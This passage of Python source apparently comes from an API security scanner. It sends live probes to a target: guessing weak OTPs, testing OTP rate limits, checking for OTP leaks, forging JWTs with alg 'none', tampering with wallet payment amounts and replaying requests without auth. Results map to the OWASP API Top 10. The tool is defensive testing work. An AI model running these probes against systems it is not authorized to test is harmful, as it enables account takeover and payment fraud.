    tested = []
    success = None
    attempts_count = 0
    last_status = 0
    for otp in WEAK_OTPS:
        tested.append(otp)
        for url in urls[:4]:
            for pattern in body_patterns:
                body = {key: (otp if value == "{otp}" else value) for key, value in pattern.items()}
                attempt = await _post_attempt(client, url, body, headers, sem or asyncio.Semaphore(4))
                attempts_count += 1
                last_status = attempt.get("status") or 0
                if _json_like_attempt(attempt):
                    token, _source = _token_from_response(
                        _response_from_attempt(attempt),
                        attempt.get("json"),
                    )
                    if _ok_attempt(attempt) and (token or _success_markers(attempt.get("json"))):
                        success = {
                            "otp": otp,
                            "url": url,
                            "status": last_status,
                            "json": attempt.get("json"),
                            "text": attempt.get("text"),
                            "raw_request_curl": _curl_request("POST", url, headers, body),
                        }
                        break
                    # JSON endpoint already answered: keep the weak-OTP probe
                    # budget bounded instead of trying every body shape.
                    if last_status not in (404, 405):
                        break
            if success:
                break
        if success:
            break
    vulnerable = bool(success)
    return _check_result(
        "otp_weak_backdoor",
        vulnerable=vulnerable,
        http_status=(success or {}).get("status") or last_status,
        endpoint=(success or {}).get("url") or (urls[0] if urls else target),
        method="POST",
        raw_request_curl=(success or {}).get("raw_request_curl") or "",
        raw_response_json=(success or {}).get("text") or "",
        extra={
            "otp_tested": tested,
            "successful_default_otp": (success or {}).get("otp") or "",
            "attempts_count": attempts_count,
            "successful_json": (success or {}).get("json"),
        },
    )


async def _otp_rate_check(
    client: httpx.AsyncClient,
    target: str,
    phone: str,
    login_url: str,
) -> dict:
    digits = _digits(phone)
    headers = _base_headers("", authorized=True)
    urls = _endpoint_urls(target, LOGIN_PATHS, explicit=login_url)
    # Find a JSON verify endpoint first (single wrong-OTP probe per route).
    endpoint = ""
    for url in urls[:6]:
        body = {"phone": digits, "otp": "000000"}
        attempt = await _post_attempt(client, url, body, headers, asyncio.Semaphore(2))
        if _json_like_attempt(attempt):
            endpoint = url
            break
    endpoint = endpoint or (urls[0] if urls else target)
    statuses = []
    bodies = []
    rate_limited = False
    for index in range(5):
        otp = f"99{index:04d}"
        body = {"phone": digits, "otp": otp}
        attempt = await _post_attempt(client, endpoint, body, headers, asyncio.Semaphore(2))
        status = attempt.get("status") or 0
        statuses.append(status)
        text = (attempt.get("text") or "").lower()
        bodies.append(attempt.get("text") or "")
        if status == 429 or status == 423 or any(marker in text for marker in RATE_LIMIT_MARKERS):
            rate_limited = True
            break
    vulnerable = not rate_limited
    return _check_result(
        "otp_rate_limit",
        vulnerable=vulnerable,
        http_status=statuses[-1] if statuses else 0,
        endpoint=endpoint,
        method="POST",
        raw_request_curl=_curl_request(
            "POST", endpoint, headers, {"phone": digits, "otp": "999999"}
        ),
        raw_response_json=(bodies[-1] if bodies else ""),
        extra={
            "statuses": statuses,
            "attempts": len(statuses),
            "rate_limited": rate_limited,
            "lockout_triggered": rate_limited,
        },
    )


async def run_practical_check(
    check_type: str,
    target_url: str = "",
    balance_check_url: str = "",
    login_url: str = "",
    auth_token: str = "",
    test_phone: str = "",
    test_otp: str = "",
    original_amount: float = 10,
    tampered_amount: float = 500,
    sample_payload: dict | None = None,
    method: str = "POST",
) -> dict:
    check = (check_type or "").strip()
    if check not in PRACTICAL_CHECK_TYPES:
        raise ValueError(f"Unsupported check_type: {check}")
    target = _assert_public(target_url, "target_url")
    if balance_check_url.strip():
        _assert_public(balance_check_url, "balance_check_url")
    if login_url.strip():
        _assert_public(login_url, "login_url")
    token = _clean_token(auth_token)
    if check in ("otp_response_leak", "otp_weak_backdoor", "otp_rate_limit"):
        if len(_digits(test_phone)) < 6:
            raise ValueError("A valid authorized test phone number is required for OTP checks")
    timeout = httpx.Timeout(18.0, connect=6.0)
    async with httpx.AsyncClient(timeout=timeout, follow_redirects=False) as client:
        if check == "wallet_amount_tamper":
            return await _wallet_check(
                client, target, balance_check_url, token,
                float(original_amount), float(tampered_amount), sample_payload, method,
            )
        if check == "otp_response_leak":
            send = await _send_otp_core(client, target, test_phone, token)
            leaked = bool(send.get("otp_leaked_in_response"))
            return _check_result(
                "otp_response_leak",
                vulnerable=leaked,
                http_status=send.get("http_status") or 0,
                endpoint=send.get("endpoint_used") or target,
                method="POST",
                raw_request_curl=send.get("raw_request_curl") or "",
                raw_response_json=send.get("raw_response_json") or "",
                extra={
                    "otp_leaked_in_response": leaked,
                    "leaked_otp_field": send.get("leaked_otp_field") or "",
                    "leaked_otp_value": send.get("leaked_otp_value") or "",
                    "send_otp_result": send,
                },
            )
        if check == "otp_weak_backdoor":
            return await _otp_weak_check(client, target, test_phone, login_url)
        if check == "otp_rate_limit":
            return await _otp_rate_check(client, target, test_phone, login_url)
        if check == "jwt_alg_none_tamper":
            return await _jwt_check(client, target, balance_check_url, token, method)
        if check == "unauth_replay":
            return await _unauth_check(
                client, target, balance_check_url, token,
                float(original_amount), sample_payload, method,
            )
    raise ValueError(f"Unsupported check_type: {check}")


# ---------------------------------------------------------------------------
# OWASP API Security Top 10 matrix
# ---------------------------------------------------------------------------
OWASP_DEFINITIONS = (
    ("API1:2023", "Broken Object Level Authorization", "unauth_replay"),
    ("API2:2023", "Broken Authentication", "jwt_alg_none_tamper"),
    ("API3:2023", "Broken Object Property Level Authorization", "wallet_amount_tamper"),
    ("API4:2023", "Unrestricted Resource Consumption", "otp_rate_limit"),
    ("API5:2023", "Broken Function Level Authorization", "unauth_replay"),
    ("API6:2023", "Unrestricted Access to Sensitive Business Flows", "wallet_amount_tamper"),
    ("API7:2023", "Server Side Request Forgery", ""),
    ("API8:2023", "Security Misconfiguration", "otp_response_leak"),
    ("API9:2023", "Improper Inventory Management", ""),
    ("API10:2023", "Unsafe Consumption of APIs", ""),
)


def build_owasp_api_matrix(checks: list[dict] | None = None, discovery: dict | None = None) -> dict:
    by_type = {str(item.get("check_type")): item for item in (checks or [])}
    items = []
    for api_id, name, related in OWASP_DEFINITIONS:
        check = by_type.get(related) if related else None
        if check is None:
            status = "NOT_TESTED"
            evidence_en = "Not exercised in this run; no live probe was performed for this category."
            evidence_hi = "Is run me test nahi hua; is category ke liye live probe nahi chala."
        elif check.get("applicable") is False:
            status = "NOT_TESTED"
            evidence_en = str(check.get("reason") or "Check was not applicable.")
            evidence_hi = str(check.get("explanation_hi") or "Check applicable nahi tha.")
        elif check.get("vulnerable") is True:
            status = "VULNERABLE"
            evidence_en = str(check.get("explanation_en") or "")
            evidence_hi = str(check.get("explanation_hi") or "")
        else:
            status = "PROTECTED"
            evidence_en = str(check.get("explanation_en") or "")
            evidence_hi = str(check.get("explanation_hi") or "")
        items.append(
            {
                "id": api_id,
                "name": name,
                "status": status,
                "related_check": related or "",
                "evidence_en": evidence_en,
                "evidence_hi": evidence_hi,
            }
        )
    summary = {
        "vulnerable": sum(1 for item in items if item["status"] == "VULNERABLE"),
        "protected": sum(1 for item in items if item["status"] == "PROTECTED"),
        "not_tested": sum(1 for item in items if item["status"] == "NOT_TESTED"),
    }
    return {
        "framework": "OWASP API Security Top 10 (2023)",
        "generated_at": datetime.utcnow().isoformat(),
        "items": items,
        "summary": summary,
        "discovery_verified_count": int((discovery or {}).get("verified_count") or 0),
    }


def practical_summary(checks: list[dict]) -> dict:
    vulnerable = [item.get("check_type") for item in checks if item.get("vulnerable") is True]
    not_tested = [
        item.get("check_type")
        for item in checks
        if item.get("applicable") is False or item.get("executed") is False
    ]
    return {
        "total_checks": len(checks),
        "vulnerable_count": len(vulnerable),
        "protected_count": max(0, len(checks) - len(vulnerable) - len(not_tested)),
        "not_tested_count": len(not_tested),
        "vulnerable_checks": vulnerable,
        "verdict": "VULNERABLE" if vulnerable else "PROTECTED",
    }


# ---------------------------------------------------------------------------
# Auto-full-audit bridge (reuse tamper proof, add new OTP checks when supplied)
# ---------------------------------------------------------------------------
def _derived_wallet_check(
    tamper: dict,
    target: str,
    token: str,
    original: float,
    tampered: float,
    method: str,
    sample_payload: dict | None,
) -> dict:
    raw = tamper.get("tampered_request") or {}
    payload, _ = _tamper_payload(sample_payload, original, tampered)
    vulnerable = tamper.get("verdict") == "VULNERABLE_AMOUNT_CREDITED"
    return _check_result(
        "wallet_amount_tamper",
        vulnerable=vulnerable,
        http_status=raw.get("status") or 0,
        endpoint=raw.get("url") or target,
        method=method,
        before_balance=tamper.get("before_balance"),
        after_balance=tamper.get("after_balance"),
        diff_balance=tamper.get("diff_balance"),
        raw_request_curl=_curl_request(method, target, _base_headers(token, True), payload),
        raw_response_json=raw.get("body_preview") or "",
        extra={
            "derived_from": "run_all_in_one_tamper_poc",
            "confirms_tampered_amount": raw.get("confirms_tampered_amount"),
            "static_html_endpoint": raw.get("static_html_endpoint"),
            "payload_sent": payload,
        },
    )


def _derived_jwt_check(tamper: dict, target: str, token: str, balance_url: str) -> dict:
    token_check = tamper.get("token_tamper_check") or {}
    alg = token_check.get("alg_none") or {}
    bad = token_check.get("tampered_signature") or {}
    skipped = bool(alg.get("skipped") and bad.get("skipped"))
    vulnerable = bool(alg.get("accepted") or bad.get("accepted"))
    return _check_result(
        "jwt_alg_none_tamper",
        vulnerable=vulnerable,
        http_status=(alg.get("status") if alg.get("status", 0) > 0 else bad.get("status") or 0),
        endpoint=balance_url or target,
        method="GET",
        raw_request_curl=_curl_request(
            "GET", balance_url or target, _base_headers("$FORGED_ALG_NONE_TOKEN", True), None
        ),
        raw_response_json=(alg.get("body_preview") or bad.get("body_preview") or ""),
        extra={
            "derived_from": "run_all_in_one_tamper_poc",
            "applicable": bool(token_check.get("jwt_present")) and not skipped,
            "skipped": skipped,
            "reason": alg.get("reason") or bad.get("reason") or "",
            "alg_none": alg,
            "bad_signature": bad,
            "token_masked": mask_token(token),
        },
    )


def _derived_unauth_check(tamper: dict, target: str, token: str, method: str, sample_payload, original: float) -> dict:
    unauth = tamper.get("unauth_check") or {}
    replay = tamper.get("replay_check") or {}
    payload, _ = _tamper_payload(sample_payload, original, original)
    vulnerable = bool(unauth.get("accepted_without_auth")) or bool(replay.get("credited_again"))
    return _check_result(
        "unauth_replay",
        vulnerable=vulnerable,
        http_status=unauth.get("status") or 0,
        endpoint=unauth.get("url") or target,
        method=method,
        before_balance=tamper.get("before_balance"),
        after_balance=tamper.get("after_balance"),
        diff_balance=tamper.get("diff_balance"),
        raw_request_curl=_curl_request(method, target, {"Content-Type": "application/json"}, payload),
        raw_response_json=unauth.get("body_preview") or "",
        extra={
            "derived_from": "run_all_in_one_tamper_poc",
            "unauth_accepted": bool(unauth.get("accepted_without_auth")),
            "replay_status": replay.get("status"),
            "idempotency_guard_present": bool(replay.get("guard_present")),
            "credited_again": bool(replay.get("credited_again")),
            "replay_skipped_due_to_credit": bool(replay.get("skipped_due_to_credit")),
            "token_masked": mask_token(token),
        },
    )


async def build_practical_lab_from_tamper(
    tamper: dict,
    target_url: str,
    balance_check_url: str = "",
    auth_token: str = "",
    test_phone: str = "",
    test_otp: str = "",
    login_url: str = "",
    original_amount: float = 10,
    tampered_amount: float = 500,
    sample_payload: dict | None = None,
    method: str = "POST",
    discovery: dict | None = None,
    run_otp_checks: bool = True,
) -> dict:
    token = _clean_token(auth_token)
    checks = [
        _derived_wallet_check(
            tamper, target_url, token, float(original_amount), float(tampered_amount),
            method, sample_payload,
        ),
        _derived_jwt_check(tamper, target_url, token, balance_check_url),
        _derived_unauth_check(tamper, target_url, token, method, sample_payload, float(original_amount)),
    ]
    otp_checks: list[dict] = []
    if test_phone and _digits(test_phone) and run_otp_checks:
        target_ok = bool(target_url)
        if target_ok:
            timeout = httpx.Timeout(14.0, connect=6.0)
            try:
                async with httpx.AsyncClient(timeout=timeout, follow_redirects=False) as client:
                    send = await _send_otp_core(client, target_url, test_phone, token)
                    checks.append(
                        _check_result(
                            "otp_response_leak",
                            vulnerable=bool(send.get("otp_leaked_in_response")),
                            http_status=send.get("http_status") or 0,
                            endpoint=send.get("endpoint_used") or target_url,
                            method="POST",
                            raw_request_curl=send.get("raw_request_curl") or "",
                            raw_response_json=send.get("raw_response_json") or "",
                            extra={
                                "derived_from": "live_otp_probe",
                                "otp_leaked_in_response": bool(send.get("otp_leaked_in_response")),
                                "leaked_otp_field": send.get("leaked_otp_field") or "",
                            },
                        )
                    )
                    checks.append(await _otp_weak_check(client, target_url, test_phone, login_url))
                    checks.append(await _otp_rate_check(client, target_url, test_phone, login_url))
            except Exception as exc:
                for check_type in ("otp_response_leak", "otp_weak_backdoor", "otp_rate_limit"):
                    checks.append(
                        _check_result(
                            check_type,
                            vulnerable=False,
                            extra={"executed": False, "applicable": False, "reason": type(exc).__name__},
                        )
                    )
    for check_type in ("otp_response_leak", "otp_weak_backdoor", "otp_rate_limit"):
        if not any(item.get("check_type") == check_type for item in checks):
            checks.append(
                _check_result(
                    check_type,
                    vulnerable=False,
                    extra={
                        "executed": False,
                        "applicable": False,
                        "reason": "Authorized test phone number not supplied for OTP checks",
                    },
                )
            )
    matrix = build_owasp_api_matrix(checks, discovery)
    return {
        "ok": True,
        "engine": "kavach-practical-lab-v5.2.0",
        "checks": checks,
        "summary": practical_summary(checks),
        "owasp_api_top10": matrix,
        "phone_masked": _mask_phone(test_phone) if test_phone else "",
        "otp_supplied": bool((test_otp or "").strip()),
        "safety": {
            "authorized_test_account_required": True,
            "static_html_200_rejected": True,
            "raw_token_stored": False,
            "probe_budget_bounded": True,
        },
    }
